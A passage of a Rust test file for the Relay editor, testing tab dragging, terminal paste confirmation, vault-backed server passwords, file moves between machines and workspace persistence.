    let id: Vec<u64> = a.panes[0].tabs.iter().map(|t| t.id).collect();
    a.edit(|b| b.insert("unsaved ", relay_core::buffer::Group::Typing));

    // Along the bar: the others make room, and nothing moves before the release.
    frame(&mut a);
    let to = tab_rect(&a, id[1]).center();
    drag_tab(&mut a, id[3], to);
    assert_eq!(a.drag.as_ref().unwrap().target, Some(Target::Strip { pane: 0, at: 1 }));
    assert_eq!(titles(&a, 0), ["a", "b", "c", "d"]);
    std::thread::sleep(Duration::from_millis(120));
    pointer(&mut a, to, None);
    pointer(&mut a, to, None);
    assert!(tab_rect(&a, id[1]).min.x > to.x, "a gap opens under the pointer");
    let stable = a.drag.as_ref().unwrap().target;
    for _ in 0..5 { pointer(&mut a, to, None); assert_eq!(a.drag.as_ref().unwrap().target, stable); }
    pointer(&mut a, to, Some(false));
    assert_eq!(titles(&a, 0), ["a", "d", "b", "c"]);
    assert!(a.drag.is_none() && a.panes[0].tabs[a.panes[0].active].id == id[3]);

    // Escape puts it back.
    let far = body(&a, 0).right_center() - egui::vec2(20.0, 0.0);
    drag_tab(&mut a, id[0], far);
    assert_eq!(a.drag.as_ref().unwrap().target, Some(Target::Split { pane: 0, side: Side::Right }));
    press(&mut a, egui::Key::Escape);
    pointer(&mut a, far, Some(false));
    assert_eq!((titles(&a, 0), a.panes.len()), (vec!["a".into(), "d".into(), "b".into(), "c".to_owned()], 1));

    // To the right edge, and then above that new pane.
    drag_tab(&mut a, id[3], far);
    pointer(&mut a, far, Some(false));
    assert_eq!((titles(&a, 0), titles(&a, 1), a.pane), (vec!["a".into(), "b".into(), "c".to_owned()], vec!["d".to_owned()], 1));
    assert!(a.doc().unwrap().d.buffer.text().starts_with("unsaved") && a.doc().unwrap().d.dirty());
    assert_eq!(a.tab().unwrap().id, id[3], "the tab itself moved, with its view");
    let top = body(&a, 1).center_top() + egui::vec2(0.0, 15.0);
    drag_tab(&mut a, id[0], top);
    pointer(&mut a, top, Some(false));
    let (new, old) = (crate::panes::rect(a.split.place(a.pane_area).0[2]), crate::panes::rect(a.split.place(a.pane_area).0[1]));
    assert!(titles(&a, 2) == ["a"] && new.max.y <= old.min.y && new.min.x == old.min.x, "{new} {old}");

    // Its only tab back onto the first bar: the pane goes away.
    let bar = tab_rect(&a, id[1]).left_center() + egui::vec2(3.0, 0.0);
    drag_tab(&mut a, id[0], bar);
    pointer(&mut a, bar, Some(false));
    assert_eq!((titles(&a, 0), a.panes.len()), (vec!["a".into(), "b".into(), "c".to_owned()], 2));
    // Onto the middle of the other pane, which then shows the document once.
    let mid = body(&a, 1).center();
    drag_tab(&mut a, id[1], mid);
    assert_eq!(a.drag.as_ref().unwrap().target, Some(Target::Into { pane: 1 }));
    pointer(&mut a, mid, Some(false));
    assert_eq!(titles(&a, 1), ["d", "b"]);
    // The only tab of a pane cannot be split off it.
    a.single_pane();
    commands::run(&mut a, Cmd::NewFile);
    let last = a.tab().unwrap().id;
    let edge = body(&a, 0).left_center() + egui::vec2(10.0, 0.0);
    drag_tab(&mut a, last, edge);
    pointer(&mut a, edge, Some(false));
    drag_tab(&mut a, last, edge);
    assert_eq!(a.drag.as_ref().unwrap().target, None);
    pointer(&mut a, edge, Some(false));
    assert_eq!(a.panes.len(), 2);
}

#[test]
fn long_tab_bars_scroll() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let names: Vec<String> = (0..40).map(|i| format!("a rather long name {i}")).collect();
    a.open_here(files(&d.path().join("p"), &names.iter().map(String::as_str).collect::<Vec<_>>()));
    until(&mut a, "the files", |a| a.panes[0].tabs.len() == 40);
    frame(&mut a);
    let id: Vec<u64> = a.panes[0].tabs.iter().map(|t| t.id).collect();
    let end = a.panes[0].scroll;
    assert!(end > 500.0 && a.ctx.read_response(egui::Id::unique(("tab", id[39]))).is_some(), "the active tab is in view");
    // Dragging against the left edge brings the others along.
    let edge = tab_rect(&a, id[39]).center();
    let left = egui::pos2(a.pane_area.x + 5.0, edge.y);
    drag_tab(&mut a, id[39], left);
    let t = Instant::now();
    while a.panes[0].scroll > 0.0 { assert!(t.elapsed() < Duration::from_secs(10)); pointer(&mut a, left, None); }
    pointer(&mut a, left, Some(false));
    assert_eq!(a.panes[0].tabs[0].id, id[39]);
    // Closing tabs never leaves the bar scrolled beyond its end.
    a.panes[0].active = 39;
    frame(&mut a);
    while a.panes[0].tabs.len() > 2 { a.drop_tab(a.panes[0].tabs[2].id); }
    frame(&mut a);
    assert_eq!(a.panes[0].scroll, 0.0);
}

#[cfg(unix)]
#[test]
fn terminals_copy_and_paste() {
    use egui::{Event, Key, Modifiers, OutputCommand, ViewportCommand};
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    a.settings.terminal_shell = "/bin/cat".into();
    crate::terminal_view::open(&mut a, MachineId::local(), Some("/".into()));
    until(&mut a, "the terminal", |a| a.terms[0].term.is_some());
    let text = |a: &App| crate::terminal_view::content(&a.terms[0]);
    for _ in 0..3 { frame(&mut a); }
    let line = "déjà vu — 漢字 ok";
    input(&mut a, vec![Event::Paste(format!("{line}\nsecond line\n"))]);
    // This program would take the first line as entered at once.
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    for _ in 0..2 { frame(&mut a); }
    assert!(!text(&a).contains("second line"));
    press(&mut a, Key::Enter);
    assert!(!a.dialogs.is_empty(), "nobody agrees by typing on");
    push(&mut a, "Paste");
    until(&mut a, "both lines", |a| text(a).contains("second line"));
    // One line that would run at once is asked about as well.
    input(&mut a, vec![Event::Paste("harmless".into())]);
    until(&mut a, "a line without an end", |a| text(a).contains("harmless"));
    for end in ["\n", "\r", "\r\n"] {
        input(&mut a, vec![Event::Paste(format!("run me{end}"))]);
        assert!(!a.dialogs.is_empty() && !text(&a).contains("run me"), "{end:?}");
        a.dialogs.clear();
        a.terms[0].focus = true;
        for _ in 0..2 { frame(&mut a); }
    }
    input(&mut a, vec![Event::Paste("run me\n".into())]);
    push(&mut a, "Paste Without Line Break");
    // Where it appears depends on when the program answers the first one.
    until(&mut a, "the line", |a| text(a).contains("run me"));
    assert!(text(&a).contains(line), "{}", text(&a));

    let key = |key, modifiers| Event::Key { key, physical_key: Some(key), pressed: true, repeat: false, modifiers };
    // On macOS both are Cmd shortcuts, which arrive as events, and Ctrl is only that.
    let mac = cfg!(target_os = "macos");
    let (ctrl, both) = (if mac { Modifiers::CTRL } else { Modifiers::CTRL | Modifiers::COMMAND }, Modifiers::CTRL | Modifiers::SHIFT | Modifiers::COMMAND);
    let copy = || if mac { Event::Copy } else { key(Key::C, both) };
    let copied = |o: &egui::FullOutput| o.platform_output.commands.iter().find_map(|c| if let OutputCommand::CopyText(t) = c { Some(t.clone()) } else { None });
    let asked = |o: &egui::FullOutput| o.viewport_output.values().flat_map(|v| &v.commands).any(|c| matches!(c, ViewportCommand::RequestPaste));
    // Without a selection there is nothing to copy, and nothing else happens.
    let o = output(&mut a, vec![copy()]);
    assert_eq!(copied(&o), None);
    // Selected with the mouse over two lines.
    let r = a.ctx.read_response(egui::Id::unique(("term", a.terms[0].id))).unwrap().rect;
    let (from, to) = (r.min + egui::vec2(9.0, 8.0), r.min + egui::vec2(700.0, 24.0));
    pointer(&mut a, from, None);
    pointer(&mut a, from, Some(true));
    for i in 1..=4 { pointer(&mut a, from + (to - from) * (i as f32 / 4.0), None); }
    pointer(&mut a, to, Some(false));
    let o = output(&mut a, vec![copy()]);
    let s = copied(&o).expect("something is copied");
    assert!(s.starts_with(&line[..8]) && s.contains("\n"), "{s:?}");
    // Asked for with Ctrl+Shift+V, the text arrives as an event.
    if !mac {
        let before = text(&a);
        let o = output(&mut a, vec![key(Key::V, both)]);
        assert!(asked(&o) && a.ws.layout.terminal);
        assert_eq!(text(&a), before, "the key itself types nothing");
    }
    // Ctrl+C interrupts, even with a selection.
    input(&mut a, vec![Event::ModifiersChanged(ctrl)]);
    pointer(&mut a, from, Some(true));
    for i in 1..=4 { pointer(&mut a, from + (to - from) * (i as f32 / 4.0), None); }
    pointer(&mut a, to, Some(false));
    input(&mut a, vec![Event::Key { key: Key::C, physical_key: None, pressed: true, repeat: false, modifiers: ctrl }]);
    until(&mut a, "the end of the program", |a| a.terms[0].term.as_ref().unwrap().exited());
}

#[test]
fn servers_offer_three_ways_to_sign_in() {
    use relay_core::vault::Secret;
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let password = |a: &App| a.engine.vault.lock().unwrap().password("s", &a.engine.host("s").unwrap().endpoint()).map(|p| p.expose().to_owned());
    // A profile of an earlier version, in which nothing in particular was chosen.
    let h = HostProfile { id: "s".into(), name: "box".into(), host: "127.0.0.1".into(), port: 9, ..Default::default() };
    assert_eq!(h.auth, Auth::Default);
    a.engine.put_host(h.clone()).unwrap();
    a.show_servers(Some(h.clone()));
    for _ in 0..3 { frame(&mut a); }
    let text = painted(&mut a);
    for s in ["Password", "SSH key", "SSH agent", "Advanced"] { assert!(text.contains(&s.to_owned()), "{s}"); }
    for s in ["Automatic", "Vault identity", "Connect through"] { assert!(!text.contains(&s.to_owned()), "{s}"); }

    // Without the vault, the password is not kept anywhere.
    let p = || Some(Secret::new("hunter2"));
    crate::servers::store(&mut a, HostProfile { auth: Auth::AskPassword, ..h.clone() }, p(), false, false).unwrap();
    assert_eq!(a.engine.host("s").unwrap().auth, Auth::AskPassword);
    a.engine.vault.lock().unwrap().lock();
    // In a locked vault nothing can be saved, and the profile stays as it was.
    assert!(crate::servers::store(&mut a, HostProfile { auth: Auth::AskPassword, ..h.clone() }, p(), true, false).is_err());
    assert_eq!(a.engine.host("s").unwrap().auth, Auth::AskPassword);
    a.engine.vault.lock().unwrap().unlock("m").unwrap();
    assert!(crate::servers::store(&mut a, HostProfile { auth: Auth::AskPassword, ..h.clone() }, None, true, false).is_err());
    crate::servers::store(&mut a, HostProfile { auth: Auth::AskPassword, ..h.clone() }, p(), true, false).unwrap();
    assert_eq!((a.engine.host("s").unwrap().auth, password(&a).as_deref()), (Auth::SavedPassword, Some("hunter2")));
    // Saving the rest of the profile keeps it, clearing the checkbox removes it.
    crate::servers::store(&mut a, HostProfile { auth: Auth::SavedPassword, ..h.clone() }, None, true, false).unwrap();
    assert!(password(&a).is_some());
    // For another place it has to be entered again, and what was allowed there is not allowed here.
    let place = Location::new(MachineId("s".into()), "/");
    a.trust("clipboard", place.clone(), vec![]);
    for moved in [HostProfile { user: "eve".into(), ..h.clone() }, HostProfile { host: "127.0.0.2".into(), ..h.clone() }, HostProfile { port: 10, ..h.clone() }] {
        assert!(crate::servers::store(&mut a, HostProfile { auth: Auth::SavedPassword, ..moved }, None, true, false).is_err());
        assert_eq!((a.engine.host("s").unwrap().port, password(&a).as_deref(), a.trusts("clipboard", &place, &[])), (9, Some("hunter2"), true));
    }
    crate::servers::store(&mut a, HostProfile { auth: Auth::SavedPassword, port: 10, ..h.clone() }, Some(Secret::new("other")), true, false).unwrap();
    assert_eq!((password(&a).as_deref(), a.trusts("clipboard", &place, &[])), (Some("other"), false));
    crate::servers::store(&mut a, HostProfile { auth: Auth::SavedPassword, ..h.clone() }, p(), true, false).unwrap();
    // A vault that cannot be written leaves the password, and so the profile.
    let vault = walk(d.path()).into_iter().find(|f| f.file_name().is_some_and(|n| n.to_string_lossy().contains("vault"))).unwrap();
    let kept = std::fs::read(&vault).unwrap();
    std::fs::remove_file(&vault).unwrap();
    std::fs::create_dir(&vault).unwrap();
    assert!(crate::servers::store(&mut a, HostProfile { auth: Auth::Agent, ..h.clone() }, None, false, false).is_err());
    a.show_servers(Some(h.clone()));
    push(&mut a, "Delete…");
    push(&mut a, "Delete");
    assert!(a.toasts.iter().any(|t| t.text.contains("was not deleted")));
    assert_eq!((a.engine.host("s").unwrap().auth, password(&a).as_deref()), (Auth::SavedPassword, Some("hunter2")));
    std::fs::remove_dir(&vault).unwrap();
    std::fs::write(&vault, kept).unwrap();
    a.dialogs.clear();
    // Another way to sign in needs no password, so none is kept.
    crate::servers::store(&mut a, HostProfile { auth: Auth::Agent, ..h.clone() }, None, true, false).unwrap();
    assert!(!a.engine.vault.lock().unwrap().has_password("s"));
    crate::servers::store(&mut a, HostProfile { auth: Auth::AskPassword, ..h.clone() }, p(), true, false).unwrap();
    crate::servers::store(&mut a, HostProfile { auth: Auth::SavedPassword, ..h }, None, false, false).unwrap();
    assert_eq!((a.engine.host("s").unwrap().auth, password(&a)), (Auth::AskPassword, None));
    for f in walk(d.path()) { assert!(!String::from_utf8_lossy(&std::fs::read(&f).unwrap()).contains("hunter2"), "{f:?}"); }
}

fn walk(d: &std::path::Path) -> Vec<std::path::PathBuf> {
    std::fs::read_dir(d).unwrap().flatten().flat_map(|e| if e.path().is_dir() { walk(&e.path()) } else { vec![e.path()] }).collect()
}

/// The middle of a row of the explorer.
fn row(a: &mut App, name: &str) -> egui::Pos2 {
    let t = texts(a);
    t.iter().find(|t| t.0 == name && t.1.min.x < 200.0).unwrap_or_else(|| panic!("{name} is not in {t:?}")).1.center()
}
fn click(a: &mut App, p: egui::Pos2, modifiers: egui::Modifiers) {
    for pressed in [true, false] { input(a, vec![egui::Event::ModifiersChanged(modifiers), egui::Event::PointerMoved(p), egui::Event::PointerButton { pos: p, button: egui::PointerButton::Primary, pressed, modifiers }]); }
    input(a, vec![egui::Event::ModifiersChanged(egui::Modifiers::NONE)]);
}
fn drag_file(a: &mut App, from: &str, to: &str) {
    let (from, to) = (row(a, from), row(a, to));
    pointer(a, from, None);
    pointer(a, from, Some(true));
    for i in 1..=4 { pointer(a, from + (to - from) * (i as f32 / 4.0), None); }
    pointer(a, to, None);
    pointer(a, to, Some(false));
    frame(a);
}
#[cfg(unix)]
fn chosen(a: &App) -> Vec<&str> { a.tree.selected.iter().map(|l| l.name()).collect() }
fn root(a: &mut App, dir: &Path) -> Location {
    let l = local(&real(dir));
    a.add_root(l.clone());
    l
}

#[cfg(unix)]
#[test]
fn dropped_files_move_within_a_machine() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let test = d.path().join("test");
    files(&test, &["test1.txt", "test2.txt", "test3.txt", "twin.txt"]);
    files(&test.join("ex"), &["twin.txt"]);
    files(&test.join("dir/deep"), &["inner.txt"]);
    files(&d.path().join("second"), &["other.txt"]);
    let l = root(&mut a, &test);
    let second = root(&mut a, &d.path().join("second"));
    until(&mut a, "both folders", |a| shows(a, "test3.txt") && shows(a, "other.txt"));

    // An open file with unsaved text moves along.
    a.open(l.join("test1.txt"));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    let doc = a.doc_id().unwrap();
    a.edit(|b| b.insert("unsaved ", relay_core::buffer::Group::Single));
    drag_file(&mut a, "test1.txt", "ex");
    assert!(a.dialogs.is_empty(), "no question within a machine");
    let to = l.join("ex/test1.txt");
    until(&mut a, "the move", |a| a.docs[&doc].d.location.as_ref() == Some(&to) && !shows(a, "test1.txt"));
    assert!(!test.join("test1.txt").exists());
    assert_eq!(a.docs[&doc].d.buffer.text(), "unsaved text of test1.txt\n");
    commands::run(&mut a, Cmd::Save);
    until(&mut a, "saving at the new place", |a| !a.docs[&doc].d.dirty());
    assert_eq!(std::fs::read_to_string(test.join("ex/test1.txt")).unwrap(), "unsaved text of test1.txt\n");
    assert!(!test.join("test1.txt").exists());

    // Several at once, selected with Ctrl and Shift, to another root.
    let none = egui::Modifiers::NONE;
    let p = row(&mut a, "dir"); click(&mut a, p, none);
    until(&mut a, "the subfolder", |a| shows(a, "deep"));
    let p = row(&mut a, "test3.txt"); click(&mut a, p, egui::Modifiers::COMMAND | egui::Modifiers::CTRL);
    assert_eq!(chosen(&a), ["dir", "test3.txt"]);
    let p = row(&mut a, "test2.txt"); click(&mut a, p, egui::Modifiers::COMMAND | egui::Modifiers::CTRL);
    let p = row(&mut a, "test3.txt"); click(&mut a, p, egui::Modifiers::SHIFT);
    assert_eq!(chosen(&a), ["test2.txt", "test3.txt"]);
    drag_file(&mut a, "test2.txt", "second");
    until(&mut a, "both files", |a| ["test2.txt", "test3.txt"].iter().all(|n| second.path.as_str() != "" && d.path().join("second").join(n).exists() && !test.join(n).exists()) && a.transfers.is_empty());
    assert!(a.dialogs.is_empty());

    // An open folder stays open where it goes.
    until(&mut a, "the list", |a| shows(a, "test2.txt"));
    drag_file(&mut a, "dir", "second");
    until(&mut a, "the folder", |a| !test.join("dir").exists() && a.ws.layout.expanded.contains(&second.join("dir")));
    until(&mut a, "its content", |a| a.transfers.is_empty() && shows(a, "deep"));
    // Not into itself.
    until(&mut a, "rest", |a| a.transfers.is_empty());
    drag_file(&mut a, "dir", "deep");
    a.transfer(vec![second.join("dir")], second.join("dir/deep"), true);
    until(&mut a, "nothing", |a| a.transfers.is_empty());
    assert!(d.path().join("second/dir/deep/inner.txt").exists());

    // A name that is taken: nothing is replaced, and both can be kept.
    drag_file(&mut a, "twin.txt", "ex");
    until(&mut a, "the question", |a| !a.dialogs.is_empty());
    assert_eq!(std::fs::read_to_string(test.join("ex/twin.txt")).unwrap(), "text of twin.txt\n");
    assert!(test.join("twin.txt").exists() && painted(&mut a).contains(&"Keep Both".to_owned()));
    press(&mut a, egui::Key::Enter);
    until(&mut a, "the second name", |a| test.join("ex/twin copy.txt").exists() && a.transfers.is_empty());
    assert!(!test.join("twin.txt").exists());

    // Without permission, everything stays and the reason is shown.
    use std::os::unix::fs::PermissionsExt;
    if unsafe { libc::geteuid() } == 0 { return; }
    let fixed = std::fs::Permissions::from_mode(0o555);
    std::fs::set_permissions(test.join("ex"), fixed).unwrap();
    a.toasts.clear();
    a.transfer(vec![second.join("other.txt")], l.join("ex"), true);
    until(&mut a, "the reason", |a| a.toasts.iter().any(|t| t.text.contains("permission denied")));
    assert!(d.path().join("second/other.txt").exists());
    std::fs::set_permissions(test.join("ex"), std::fs::Permissions::from_mode(0o755)).unwrap();
    // Nor into a folder that is read-only in Relay.
    a.ws.member_mut(&MachineId::local()).roots[0].read_only = true;
    a.transfer(vec![second.join("other.txt")], l.join("ex"), true);
    assert!(a.transfers.is_empty() && d.path().join("second/other.txt").exists());
}

#[test]
fn dropped_files_ask_between_machines() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let (t, two) = add_server(&mut a, d.path(), "beta").unwrap();
    let (home, other) = (real(s.dir.join("home")), real(t.dir.join("home")));
    std::fs::create_dir(home.join("inbox")).unwrap();
    std::fs::create_dir(other.join("outbox")).unwrap();
    std::fs::write(home.join("here.txt"), "remote").unwrap();
    let test = d.path().join("test");
    files(&test, &["a.txt", "b.txt"]);
    files(&test.join("pack/sub"), &["c.txt"]);
    root(&mut a, &test);
    a.join(&id);
    a.join(&two);
    until(&mut a, "both servers", |a| shows(a, "inbox") && shows(a, "outbox") && shows(a, "a.txt"));

    // On one server, files move without a question.
    drag_file(&mut a, "here.txt", "inbox");
    assert!(a.dialogs.is_empty());
    until(&mut a, "the remote move", |_| home.join("inbox/here.txt").exists() && !home.join("here.txt").exists());

    drag_file(&mut a, "a.txt", "inbox");
    let text = painted(&mut a);
    for b in ["Copy", "Move", "Cancel"] { assert!(text.contains(&b.to_owned()), "{b}"); }
    press(&mut a, egui::Key::Escape);
    assert!(a.dialogs.is_empty() && a.transfers.is_empty() && !home.join("inbox/a.txt").exists());

    let choose = |a: &mut App, what: &str| {
        for _ in 0..2 { frame(a); }
        let p = texts(a).into_iter().find(|t| t.0 == what).unwrap().1.center();
        click(a, p, egui::Modifiers::NONE);
    };
    drag_file(&mut a, "a.txt", "inbox");
    choose(&mut a, "Copy");
    until(&mut a, "the copy", |a| home.join("inbox/a.txt").exists() && a.transfers.is_empty());
    assert!(test.join("a.txt").exists());

    // Moved together with a document that has unsaved text.
    let l = local(&real(&test));
    a.open(l.join("b.txt"));
    until(&mut a, "the file", |a| a.doc().is_some_and(|d| !d.d.buffer.is_empty()));
    let doc = a.doc_id().unwrap();
    a.edit(|b| b.insert("unsaved ", relay_core::buffer::Group::Single));
    a.tree.selected = vec![l.join("b.txt"), l.join("pack")];
    drag_file(&mut a, "b.txt", "inbox");
    choose(&mut a, "Move");
    until(&mut a, "the move", |a| a.transfers.is_empty() && a.docs[&doc].d.location.as_ref().unwrap().machine == id);
    assert!(home.join("inbox/pack/sub/c.txt").exists() && !test.join("pack").exists() && !test.join("b.txt").exists());
    assert_eq!(std::fs::read_to_string(home.join("inbox/b.txt")).unwrap(), "text of b.txt\n");
    commands::run(&mut a, Cmd::Save);
    until(&mut a, "saving on the server", |a| !a.docs[&doc].d.dirty());
    assert_eq!(std::fs::read_to_string(home.join("inbox/b.txt")).unwrap(), "unsaved text of b.txt\n");

    // From one server to the other.
    a.transfer(vec![Location::new(id.clone(), home.join("inbox").to_str().unwrap())], Location::new(two.clone(), other.join("outbox").to_str().unwrap()), true);
    until(&mut a, "the other server", |a| a.docs[&doc].d.location.as_ref().unwrap().machine == two);
    assert!(other.join("outbox/inbox/pack/sub/c.txt").exists() && !home.join("inbox").exists());
}

/// The places of the workspace indicators, from left to right.
fn dots(a: &mut App) -> Vec<egui::Rect> {
    frame(a);
    a.spaces.iter().map(|s| a.ctx.read_response(egui::Id::unique(("workspace", &s.0))).unwrap().rect).collect()
}

#[cfg(unix)]
#[test]
fn workspaces_stay_alive_while_others_are_shown() {
    use relay_core::buffer::Group;
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let Some((s, id)) = add_server(&mut a, d.path(), "alpha") else { return };
    let one = files(&d.path().join("one"), &["a.txt", "b.txt"]);
    let two = files(&d.path().join("two"), &["c.txt"]);
    let first = a.ws.id.clone();
    a.rename_workspace(&first, "First".into());
    root(&mut a, &d.path().join("one"));
    a.join(&id);
    a.open_here(one.clone());
    until(&mut a, "both files and the server", |a| a.docs.len() == 2 && a.engine.state(&id).online() && shows(a, "home"));
    a.edit(|b| b.insert("unsaved ", Group::Single));
    a.split_pane(false);
    let doc = a.doc_id().unwrap();
    a.settings.terminal_shell = "/bin/cat".into();
    crate::terminal_view::open(&mut a, MachineId::local(), Some("/".into()));
    until(&mut a, "a terminal", |a| a.terms[0].term.is_some());
    let (layout, explorer, tabs, term) = (a.split.clone(), sidebar::outline(&a), titles(&a, 0), a.terms[0].id);

    // Another workspace is empty, but the first goes on behind it.
    a.create_workspace("Second".into());
    let second = a.ws.id.clone();
    frame(&mut a);
    assert!(a.terms.is_empty() && titles(&a, 0).is_empty() && !shows(&a, "a.txt") && a.split != layout);
    assert!(a.engine.state(&id).online());
    a.rooms[&first].terms[0].term.as_ref().unwrap().write("typed\n");
    root(&mut a, &d.path().join("two"));
    // A file asked for just before switching opens where it was asked for.
    a.open(two[0].clone());
    a.switch_to(&first);
    until(&mut a, "the file in the other workspace", |a| a.rooms[&second].panes[0].tabs.len() == 1);
    assert_eq!((a.split.clone(), sidebar::outline(&a), titles(&a, 0)), (layout.clone(), explorer.clone(), tabs.clone()));
    assert_eq!((a.terms[0].id, a.doc_id()), (term, Some(doc)));
    until(&mut a, "what was typed meanwhile", |a| crate::terminal_view::content(&a.terms[0]).contains("typed"));
    assert_eq!(a.docs[&doc].d.buffer.text(), "unsaved text of b.txt\n");
    assert!(a.engine.state(&id).online());

    // A file moved from here is followed there.
    a.switch_to(&second);
    let l = root(&mut a, &d.path().join("one"));
    std::fs::create_dir(d.path().join("one/sub")).unwrap();
    a.transfer(vec![one[1].clone()], l.join("sub"), true);
    until(&mut a, "the move", |a| a.docs[&doc].d.location.as_ref() == Some(&l.join("sub/b.txt")) && a.transfers.is_empty());
    // A document shown in both workspaces is the same one, and stays when closed in one.
    a.open(l.join("sub/b.txt"));
    until(&mut a, "the shared document", |a| a.doc_id() == Some(doc));
    let (p, i) = (a.pane, a.panes[a.pane].active);
    a.close_tab(p, i);
    assert!(a.dialogs.is_empty() && a.docs.contains_key(&doc));

    // Everything comes back after a restart, in the same order.
    a.order_workspace(&second, 0);
    a.shutdown();
    drop(a);
    drop(s);
    let mut a = start(d.path());
    assert_eq!(a.spaces.iter().map(|s| s.1.as_str()).collect::<Vec<_>>(), ["Second", "First"]);
    assert_eq!(a.ws.id, second);
    a.switch_to(&first);
    until(&mut a, "the unsaved text", |a| a.docs.values().any(|d| d.d.buffer.text() == "unsaved text of b.txt\n" && d.d.dirty()));
    assert_eq!(a.split, layout);

    // Deleting a workspace hands its unsaved text to the next one.
    a.delete_workspace(&first);
    assert_eq!((a.ws.id.clone(), a.spaces.len(), a.store.list().len()), (second.clone(), 1, 1));
    until(&mut a, "the text", |a| a.panes[a.pane].tabs.iter().any(|t| t.doc().is_some_and(|d| a.docs[&d].d.dirty())));
    a.delete_workspace(&second);
    assert_eq!(a.spaces.len(), 1);
    assert_eq!(a.docs.values().filter(|d| d.d.dirty()).count(), 1);
    a.shutdown();
    drop(a);
    let a = start(d.path());
    assert_eq!(a.docs.values().filter(|d| d.d.buffer.text() == "unsaved text of b.txt\n").count(), 1);
}

#[test]
fn an_unvisited_workspace_can_be_deleted_without_losing_text() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let first = a.ws.id.clone();
    a.create_workspace("Other".into());
    let other = a.ws.id.clone();
    a.new_file();
    a.edit(|b| b.insert("scratch", relay_core::buffer::Group::Single));
    a.switch_to(&first);
    a.shutdown();
    drop(a);
    let mut a = start(d.path());
    assert!(a.docs.is_empty() && a.ws.id == first);
    a.delete_workspace(&other);
    assert_eq!(a.doc().unwrap().d.buffer.text(), "scratch");
}

#[test]
fn indicators_are_at_the_bottom_of_the_sidebar() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let names: Vec<String> = (0..80).map(|i| format!("{i}.txt")).collect();
    files(&d.path().join("many"), &names.iter().map(|n| n.as_str()).collect::<Vec<_>>());
    root(&mut a, &d.path().join("many"));
    until(&mut a, "a long list", |a| shows(a, "79.txt"));
    let first = a.ws.id.clone();
    assert_eq!(dots(&mut a).len(), 1);
    for n in ["B", "C", "D"] { a.create_workspace(n.into()); }
    a.switch_to(&first);
    for _ in 0..3 { frame(&mut a); }
    let r = dots(&mut a);
    // Right above the status bar and in the middle, wherever the list is.
    let (status, w) = (800.0 - 23.0, a.ws.layout.sidebar_width);
    assert!(r.iter().all(|r| (r.max.y - status).abs() < 1.5), "{r:?}");
    assert!(((r[0].min.x + r[3].max.x) / 2.0 - w / 2.0).abs() < 2.0, "{r:?} in {w}");
    input(&mut a, vec![egui::Event::PointerMoved(egui::pos2(60.0, 300.0)), egui::Event::MouseWheel { unit: egui::MouseWheelUnit::Point, delta: egui::vec2(0.0, -600.0), phase: egui::TouchPhase::Move, source: egui::MouseWheelSource::Unknown, modifiers: egui::Modifiers::NONE }]);
    for _ in 0..20 { frame(&mut a); std::thread::sleep(Duration::from_millis(5)); }
    assert!(!painted(&mut a).contains(&"0.txt".to_owned()), "the list scrolled");
    assert_eq!(dots(&mut a), r);

    // A click switches; dragging reorders.
    let third = a.spaces[2].0.clone();
    click(&mut a, r[2].center(), egui::Modifiers::NONE);
    assert_eq!(a.ws.id, third);
    pointer(&mut a, r[2].center(), Some(true));
    for x in [1, 0] { pointer(&mut a, r[x].center(), None); }
    pointer(&mut a, r[0].center(), Some(false));
    assert_eq!(a.spaces[0].0, third);
    assert_eq!(a.ws.id, third, "dragging is no click");
    // Hidden with the sidebar.
    a.ws.layout.sidebar = false;
    let id = egui::Id::unique(("workspace", &third));
    until(&mut a, "the sidebar to go", |a| a.ctx.read_response(id).is_none());
}

#[test]
fn many_tabs_stay_readable() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let mut names: Vec<String> = (0..20).map(|i| format!("n{i}.rs")).collect();
    names.push("a very long name that can give way to others.txt".into());
    a.open_here(files(&d.path().join("p"), &names.iter().map(String::as_str).collect::<Vec<_>>()));
    until(&mut a, "the files", |a| a.panes[0].tabs.len() == 21);
    frame(&mut a);
    let last = a.panes[0].tabs[20].id;
    let near = a.panes[0].tabs[18].id;
    assert!((tab_rect(&a, last).width() - 100.0).abs() < 1.0);
    assert!(tab_rect(&a, near).width() >= 79.0, "{:?}", tab_rect(&a, near));
}

#[test]
fn opening_the_palette_closes_menus() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    frame(&mut a);
    click(&mut a, egui::pos2(20.0, 12.0), egui::Modifiers::NONE);
    frame(&mut a);
    assert!(painted(&mut a).iter().any(|t| t.contains("Save As…")), "the File menu is open");
    crate::commands::run(&mut a, crate::keys::Cmd::QuickOpen);
    for _ in 0..3 { frame(&mut a); }
    assert!(a.palette.is_some() && !painted(&mut a).iter().any(|t| t.contains("Save As…")));
}

#[cfg(unix)]
#[test]
fn deleting_a_workspace_names_what_will_end() {
    let d = tempfile::tempdir().unwrap();
    let mut a = start(d.path());
    let first = a.ws.id.clone();
    a.settings.terminal_shell = "/bin/cat".into();
    crate::terminal_view::open(&mut a, MachineId::local(), Some("/".into()));
    until(&mut a, "a terminal", |a| a.terms[0].term.is_some());
    a.create_workspace("Other".into());
    a.ask_delete(first.clone());
    for _ in 0..3 { frame(&mut a); }
    let text = painted(&mut a).join(" ");
    assert!(text.contains("1 running terminal will be ended"), "{text}");
    assert!(a.rooms.contains_key(&first), "nothing happens before the answer");
}

/// Whether a page shows this colour somewhere.
fn coloured(a: &App, tab: u64, c: [u8; 3]) -> bool { a.previews.web.get(&tab).and_then(|w| w.pixels.as_ref()).is_some_and(|p| p.pixels().iter().any(|x| [x.r(), x.g(), x.b()] == c)) }
/// Its area in the window.
fn page_rect(a: &App, tab: u64) -> egui::Rect { a.ctx.read_response(egui::Id::unique(("web", tab))).unwrap().rect }
fn key(a: &mut App, key: egui::Key, modifiers: egui::Modifiers, text: Option<&str>) {
